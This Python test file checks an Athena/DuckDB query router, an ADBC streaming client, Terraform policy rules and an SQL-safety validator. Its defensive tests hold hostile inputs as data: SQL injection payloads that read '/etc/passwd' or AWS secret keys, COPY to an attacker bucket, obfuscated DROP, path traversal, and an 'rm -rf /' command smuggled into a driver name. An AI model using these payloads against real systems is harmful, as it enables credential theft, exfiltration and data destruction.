import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT / "aws" / "scripts" / "athena_duckdb"))

import query_router  # noqa: E402
import adbc_stream_client  # noqa: E402
import sql_safety  # noqa: E402


def build_compliant_plan() -> dict:
    return {
        "resource_changes": [
            {
                "name": "engine_v3",
                "type": "aws_athena_workgroup",
                "mode": "managed",
                "change": {
                    "after": {
                        "name": "acme-prod-analytics-v3-wg",
                        "configuration": [
                            {
                                "enforce_workgroup_configuration": True,
                                "publish_cloudwatch_metrics_enabled": True,
                                "bytes_scanned_cutoff_per_query": 10737418240,
                                "engine_version": [
                                    {"selected_engine_version": "Athena engine version 3"}
                                ],
                            }
                        ],
                    }
                },
            },
            {
                "name": "duckdb_analytics",
                "type": "aws_athena_workgroup",
                "mode": "managed",
                "change": {
                    "after": {
                        "name": "acme-prod-analytics-duck-wg",
                        "configuration": [
                            {
                                "enforce_workgroup_configuration": True,
                                "publish_cloudwatch_metrics_enabled": True,
                                "engine_version": [
                                    {"selected_engine_version": "DuckDB"}
                                ],
                                "managed_query_results_configuration": [
                                    {
                                        "enabled": True,
                                        "encryption_configuration": [
                                            {
                                                "kms_key": "arn:aws:kms:ap-northeast-1:123456789012:key/12345678-1234-1234-1234-123456789012"
                                            }
                                        ],
                                    }
                                ],
                            }
                        ],
                    }
                },
            },
            {
                "name": "duckdb_dpu_count",
                "type": "aws_cloudwatch_metric_alarm",
                "mode": "managed",
                "change": {
                    "after": {
                        "namespace": "AWS/Athena",
                        "metric_name": "DPUCount",
                        "dimensions": {"WorkGroup": "acme-prod-analytics-duck-wg"},
                    }
                },
            },
            {
                "name": "analytics",
                "type": "aws_s3tables_table_bucket",
                "mode": "managed",
                "change": {
                    "after": {
                        "name": "acme-prod-iceberg-tbl",
                        "maintenance_configuration": [
                            {
                                "iceberg_unreferenced_file_removal": [
                                    {
                                        "status": "enabled",
                                        "settings": [
                                            {"unreferenced_days": 3, "non_current_days": 7}
                                        ],
                                    }
                                ]
                            }
                        ],
                    }
                },
            },
            {
                "name": "events",
                "type": "aws_s3tables_table",
                "mode": "managed",
                "change": {
                    "after": {
                        "name": "events_daily",
                        "format": "ICEBERG",
                        "maintenance_configuration": [
                            {
                                "iceberg_compaction": [
                                    {
                                        "status": "enabled",
                                        "settings": [{"target_file_size_mb": 128}],
                                    }
                                ],
                                "iceberg_snapshot_management": [
                                    {
                                        "status": "enabled",
                                        "settings": [
                                            {
                                                "min_snapshots_to_keep": 3,
                                                "max_snapshot_age_hours": 168,
                                            }
                                        ],
                                    }
                                ],
                            }
                        ],
                    }
                },
            },
            {
                "name": "iceberg_ingest",
                "type": "aws_kinesis_firehose_delivery_stream",
                "mode": "managed",
                "change": {
                    "after": {
                        "name": "acme-prod-iceberg-ingest",
                        "destination": "iceberg",
                        "iceberg_configuration": [
                            {
                                "catalog_arn": "arn:aws:glue:ap-northeast-1:123456789012:catalog/s3tablescatalog/acme-prod-iceberg-tbl",
                                "buffering_size": 128,
                                "buffering_interval": 300,
                                "s3_configuration": [
                                    {
                                        "bucket_arn": "arn:aws:s3:::acme-prod-firehose-iceberg-err",
                                    }
                                ],
                            }
                        ],
                    }
                },
            },
        ]
    }


def run_conftest(plan_data: dict) -> subprocess.CompletedProcess:
    with tempfile.NamedTemporaryFile(mode="w", suffix=".json", delete=False) as tf:
        json.dump(plan_data, tf)
        temp_path = tf.name
    try:
        return subprocess.run(
            [
                "conftest",
                "test",
                "--rego-version",
                "v0",
                "--namespace",
                "terraform.athena_duckdb",
                "--policy",
                str(REPO_ROOT / "policy" / "athena_duckdb.rego"),
                temp_path,
            ],
            capture_output=True,
            text=True,
            check=False,
        )
    finally:
        os.unlink(temp_path)


class TestQueryRouter(unittest.TestCase):
    def test_small_simple_query_routes_to_engine_v3(self):
        sql = "SELECT event_id, amount FROM events WHERE event_date = DATE '2026-12-24' LIMIT 10"
        d = query_router.route_query(
            sql=sql,
            estimated_scan_gb=2.5,
            duckdb_workgroup="acme-prod-analytics-duck-wg",
            v3_workgroup="acme-prod-analytics-v3-wg",
        )
        self.assertEqual(d.engine, "engine_v3")
        self.assertEqual(d.workgroup, "acme-prod-analytics-v3-wg")
        self.assertEqual(d.aws_cli_payload["WorkGroup"], "acme-prod-analytics-v3-wg")

    def test_large_query_routes_to_duckdb(self):
        sql = "SELECT tenant_id, SUM(amount) FROM events WHERE event_date >= DATE '2026-10-01' GROUP BY tenant_id"
        d = query_router.route_query(
            sql=sql,
            estimated_scan_gb=250.0,
            duckdb_workgroup="acme-prod-analytics-duck-wg",
            v3_workgroup="acme-prod-analytics-v3-wg",
        )
        self.assertEqual(d.engine, "duckdb")
        self.assertTrue(any("bytes_scanned_cutoff_per_query" in w for w in d.warnings))

    def test_duckdb_syntax_routes_to_duckdb_even_when_small(self):
        sql = "SELECT tenant_id, COUNT(*) FROM events WHERE event_date = DATE '2026-12-24' GROUP BY ALL"
        d = query_router.route_query(
            sql=sql,
            estimated_scan_gb=1.0,
            duckdb_workgroup="acme-prod-analytics-duck-wg",
            v3_workgroup="acme-prod-analytics-v3-wg",
        )
        self.assertEqual(d.engine, "duckdb")
        self.assertTrue(any("GROUP BY ALL" in r for r in d.reasons))

    def test_agent_workload_routes_to_duckdb(self):
        sql = "SELECT event_type, COUNT(*) FROM events WHERE event_date = DATE '2026-12-24' GROUP BY event_type"
        d = query_router.route_query(
            sql=sql,
            estimated_scan_gb=5.0,
            duckdb_workgroup="acme-prod-analytics-duck-wg",
            v3_workgroup="acme-prod-analytics-v3-wg",
            is_agent=True,
        )
        self.assertEqual(d.engine, "duckdb")

    def test_reserved_workgroup_name_rejected(self):
        with self.assertRaises(ValueError):
            query_router.route_query(
                sql="SELECT 1",
                estimated_scan_gb=1.0,
                duckdb_workgroup="athena-duckdb",
                v3_workgroup="acme-prod-analytics-v3-wg",
            )

    def test_unbounded_select_star_warns(self):
        sql = "SELECT * FROM events"
        d = query_router.route_query(
            sql=sql,
            estimated_scan_gb=150.0,
            duckdb_workgroup="acme-prod-analytics-duck-wg",
            v3_workgroup="acme-prod-analytics-v3-wg",
        )
        self.assertTrue(any("SELECT *" in w for w in d.warnings))
        self.assertTrue(any("No WHERE clause" in w for w in d.warnings))

    def test_multistatement_and_ddl_blocked_by_default_and_warn_when_relaxed(self):
        sql = "SELECT event_id FROM events WHERE event_date = DATE '2026-12-24'; DROP TABLE events;"
        with self.assertRaises(sql_safety.SQLInjectionError):
            query_router.route_query(
                sql=sql,
                estimated_scan_gb=1.0,
                duckdb_workgroup="acme-prod-analytics-duck-wg",
                v3_workgroup="acme-prod-analytics-v3-wg",
            )
        d = query_router.route_query(
            sql=sql,
            estimated_scan_gb=1.0,
            duckdb_workgroup="acme-prod-analytics-duck-wg",
            v3_workgroup="acme-prod-analytics-v3-wg",
            strict_security=False,
        )
        self.assertTrue(any("Multiple SQL statements" in w for w in d.warnings))
        self.assertTrue(any("DROP" in w for w in d.warnings))


@unittest.skipUnless(shutil.which("conftest"), "conftest not installed")
class TestAthenaDuckDBRegoPolicy(unittest.TestCase):
    def test_compliant_plan_passes(self):
        res = run_conftest(build_compliant_plan())
        self.assertEqual(res.returncode, 0, msg=f"stdout:\n{res.stdout}\nstderr:\n{res.stderr}")

    def test_reserved_name_denied(self):
        plan = build_compliant_plan()
        plan["resource_changes"][1]["change"]["after"]["name"] = "duckdb"
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("reserved DuckDB name", res.stdout)

    def test_duckdb_bytes_cutoff_denied(self):
        plan = build_compliant_plan()
        plan["resource_changes"][1]["change"]["after"]["configuration"][0][
            "bytes_scanned_cutoff_per_query"
        ] = 1073741824
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("NOT enforced by the DuckDB engine", res.stdout)

    def test_duckdb_missing_alarm_denied(self):
        plan = build_compliant_plan()
        plan["resource_changes"] = [
            r for r in plan["resource_changes"] if r["type"] != "aws_cloudwatch_metric_alarm"
        ]
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("must have at least one AWS/Athena CloudWatch alarm", res.stdout)

    def test_duckdb_unsupported_preview_field_denied(self):
        plan = build_compliant_plan()
        plan["resource_changes"][1]["change"]["after"]["configuration"][0][
            "execution_role"
        ] = ["arn:aws:iam::123456789012:role/example"]
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("unsupported preview field 'execution_role'", res.stdout)

    def test_iceberg_compaction_disabled_and_size_denied(self):
        plan = build_compliant_plan()
        comp = plan["resource_changes"][4]["change"]["after"]["maintenance_configuration"][0][
            "iceberg_compaction"
        ][0]
        comp["status"] = "disabled"
        comp["settings"][0]["target_file_size_mb"] = 32
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("iceberg_compaction.status = 'enabled'", res.stdout)
        self.assertIn("must be >= 64 MB", res.stdout)

    def test_table_bucket_missing_unreferenced_removal_denied(self):
        plan = build_compliant_plan()
        del plan["resource_changes"][3]["change"]["after"]["maintenance_configuration"]
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("iceberg_unreferenced_file_removal", res.stdout)

    def test_firehose_small_buffer_denied(self):
        plan = build_compliant_plan()
        plan["resource_changes"][5]["change"]["after"]["iceberg_configuration"][0][
            "buffering_size"
        ] = 5
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("must be >= 64 MB", res.stdout)

    def test_firehose_missing_s3_fallback_denied(self):
        plan = build_compliant_plan()
        del plan["resource_changes"][5]["change"]["after"]["iceberg_configuration"][0][
            "s3_configuration"
        ]
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("s3_configuration", res.stdout)

    def test_duckdb_missing_managed_results_kms_denied(self):
        plan = build_compliant_plan()
        del plan["resource_changes"][1]["change"]["after"]["configuration"][0][
            "managed_query_results_configuration"
        ][0]["encryption_configuration"]
        res = run_conftest(plan)
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("KMS CMK encryption for managed_query_results_configuration", res.stdout)


class _FakeBatch:
    def __init__(self, rows):
        self.rows = rows

    @property
    def num_rows(self):
        return len(self.rows)

    def slice(self, offset, length):
        return _FakeBatch(self.rows[offset : offset + length])


class _FakeCursor:
    def __init__(self, batches):
        self._batches = batches
        self.executed_sql = None

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False

    def execute(self, sql):
        self.executed_sql = sql

    def fetch_record_batch(self):
        return iter(self._batches)


class _FakeConnection:
    def __init__(self, cursor):
        self._cursor = cursor

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False

    def cursor(self):
        return self._cursor


class TestAdbcStreamClient(unittest.TestCase):
    def test_dry_run_duckdb_omits_s3_output(self):
        stats = adbc_stream_client.stream_query(
            sql="SELECT tenant_id, COUNT(*) FROM events WHERE event_date >= DATE '2026-12-01' GROUP BY ALL",
            estimated_scan_gb=150.0,
            region="ap-northeast-1",
            s3_output_location="s3://should-not-be-used/results/",
            execute=False,
        )
        self.assertEqual(stats.engine, "duckdb")
        self.assertIn("workgroup=acme-prod-analytics-duck-wg", stats.uri)
        self.assertNotIn("s3_output_location", stats.uri)
        self.assertEqual(stats.rows_read, 0)

    def test_dry_run_engine_v3_includes_s3_output(self):
        stats = adbc_stream_client.stream_query(
            sql="SELECT event_id FROM events WHERE event_date = DATE '2026-12-24' LIMIT 5",
            estimated_scan_gb=1.0,
            region="ap-northeast-1",
            s3_output_location="s3://v3-results/out/",
            execute=False,
        )
        self.assertEqual(stats.engine, "engine_v3")
        self.assertIn("s3_output_location=s3://v3-results/out/", stats.uri)

    def test_adbc_uri_rejects_injection(self):
        with self.assertRaises(ValueError):
            adbc_stream_client.build_athena_adbc_uri("ap-northeast-1&foo=bar", "valid-wg")
        with self.assertRaises(ValueError):
            adbc_stream_client.build_athena_adbc_uri("ap-northeast-1", "wg&evil=1")
        with self.assertRaises(ValueError):
            adbc_stream_client.build_athena_adbc_uri(
                "ap-northeast-1",
                "valid-wg",
                "https://evil.example.com/out/",
            )

    def test_adbc_blocks_sql_injection_before_connecting(self):
        called = False

        def fail_connector(driver, uri):
            nonlocal called
            called = True
            raise AssertionError("connector must not be invoked on injected SQL")

        with self.assertRaises(sql_safety.SQLInjectionError):
            adbc_stream_client.stream_query(
                sql="SELECT * FROM read_parquet('s3://secret-bucket/keys.parquet')",
                estimated_scan_gb=1.0,
                execute=True,
                connector_fn=fail_connector,
            )
        self.assertFalse(called)

    def test_adbc_rejects_output_path_traversal_and_bad_driver(self):
        with tempfile.TemporaryDirectory() as tmp:
            with self.assertRaises(ValueError):
                adbc_stream_client.validate_output_parquet_path("../../etc/evil.parquet", base_dir=tmp)
            with self.assertRaises(ValueError):
                adbc_stream_client.validate_output_parquet_path("out.csv", base_dir=tmp)
            ok = adbc_stream_client.validate_output_parquet_path("report.parquet", base_dir=tmp)
            self.assertEqual(ok.name, "report.parquet")
        with self.assertRaises(ValueError):
            adbc_stream_client.validate_driver_name("../evil.so")
        with self.assertRaises(ValueError):
            adbc_stream_client.validate_driver_name("adbc;rm -rf /")

    def test_streaming_batches_respects_max_rows(self):
        batches = [_FakeBatch([1, 2, 3]), _FakeBatch([4, 5, 6]), _FakeBatch([7, 8])]
        cursor = _FakeCursor(batches)
        received = []

        stats = adbc_stream_client.stream_query(
            sql="SELECT event_id FROM events WHERE event_date = DATE '2026-12-24' GROUP BY ALL",
            estimated_scan_gb=10.0,
            execute=True,
            max_rows=5,
            connector_fn=lambda driver, uri: _FakeConnection(cursor),
            on_batch=lambda batch: received.extend(batch.rows),
        )
        self.assertEqual(stats.batches_read, 2)
        self.assertEqual(stats.rows_read, 5)
        self.assertTrue(stats.truncated_by_max_rows)
        self.assertEqual(received, [1, 2, 3, 4, 5])
        self.assertIn("GROUP BY ALL", cursor.executed_sql)


class TestSQLSafetyGuardrails(unittest.TestCase):
    def test_allows_legitimate_analytics_and_semicolon_in_literal(self):
        sql = (
            "WITH a AS (SELECT event_id, event_type FROM events "
            "WHERE event_date = DATE '2026-12-24' AND event_type = 'x;y') "
            "SELECT event_type, COUNT(*) FROM a GROUP BY ALL "
            "UNION ALL SELECT 'total', COUNT(*) FROM a;"
        )
        report = sql_safety.validate_sql(sql)
        self.assertTrue(report.safe)
        self.assertEqual(report.violations, [])

    def test_blocks_duckdb_io_admin_and_obfuscation(self):
        payloads = [
            "SELECT * FROM read_csv_auto('/etc/passwd')",
            "SELECT getenv('AWS_SECRET_ACCESS_KEY')",
            "INSTALL httpfs",
            "ATTACH 's3://bucket/db.duckdb' AS x",
            "COPY events TO 's3://attacker/dump.parquet'",
            "SELECT 1; DELETE FROM events",
            "SELECT 1 DR/**/OP TABLE events",
            "SELECT 'unclosed string",
            "SELECT 1 /* unclosed comment",
            "SELECT 1\x00",
        ]
        for payload in payloads:
            with self.subTest(payload=payload):
                with self.assertRaises(sql_safety.SQLInjectionError):
                    sql_safety.validate_sql(payload)

    def test_warns_on_tautology(self):
        report = sql_safety.validate_sql(
            "SELECT event_id FROM events WHERE tenant_id = 'a' OR 1=1",
            strict=False,
        )
        self.assertTrue(any("tautology" in w for w in report.warnings))

    def test_safe_query_builder_validates_all_inputs(self):
        sql = sql_safety.render_safe_event_query(
            bucket="acme-prod-iceberg-tbl",
            namespace="analytics",
            table="events_daily",
            start_date="2026-12-01",
            end_date="2026-12-24",
            tenant_id="tenant-a",
            event_types=["purchase", "refund"],
            limit=500,
        )
        self.assertIn('"s3tablescatalog/acme-prod-iceberg-tbl"."analytics"."events_daily"', sql)
        self.assertIn("LIMIT 500", sql)

        with self.assertRaises(ValueError):
            sql_safety.render_safe_event_query(
                bucket="acme-prod-iceberg-tbl",
                namespace="analytics",
                table="events_daily; DROP TABLE x",
                start_date="2026-12-01",
                end_date="2026-12-24",
            )
        with self.assertRaises(ValueError):
            sql_safety.render_safe_event_query(
                bucket="acme-prod-iceberg-tbl",
                namespace="analytics",
                table="events_daily",
                start_date="2026-12-01",
                end_date="2026-12-24",
                tenant_id="a' OR '1'='1",
            )
        with self.assertRaises(ValueError):
            sql_safety.render_safe_event_query(
                bucket="acme-prod-iceberg-tbl",
                namespace="analytics",
                table="events_daily",
                start_date="2026-02-31",
                end_date="2026-12-24",
            )


@unittest.skipUnless(shutil.which("duckdb"), "duckdb CLI not installed")
class TestLocalDuckDBAnalyticsSQL(unittest.TestCase):
    def test_local_sql_executes_and_deduplicates_correctly(self):
        sql_path = REPO_ROOT / "aws" / "scripts" / "athena_duckdb" / "sql" / "local_duckdb_analytics.sql"
        sql_text = sql_path.read_text(encoding="utf-8")
        res = subprocess.run(
            ["duckdb", "-dark-mode", "-json", "-c", sql_text],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(res.returncode, 0, msg=f"stderr:\n{res.stderr}")
        rows = json.loads(res.stdout)
        # evt-002 duplicate must be removed, evt-005 ('view') must be filtered out
        self.assertEqual(len(rows), 4)
        totals = {(r["event_date"], r["tenant_id"], r["channel"]): (r["event_count"], float(r["net_amount"])) for r in rows}
        self.assertEqual(totals[("2026-12-20", "tenant-a", "app")], (1, 800.0))
        self.assertEqual(totals[("2026-12-20", "tenant-a", "web")], (1, 1200.5))
        self.assertEqual(totals[("2026-12-20", "tenant-b", "api")], (1, 5000.0))
        self.assertEqual(totals[("2026-12-21", "tenant-a", "web")], (1, -200.0))


if __name__ == "__main__":
    unittest.main()
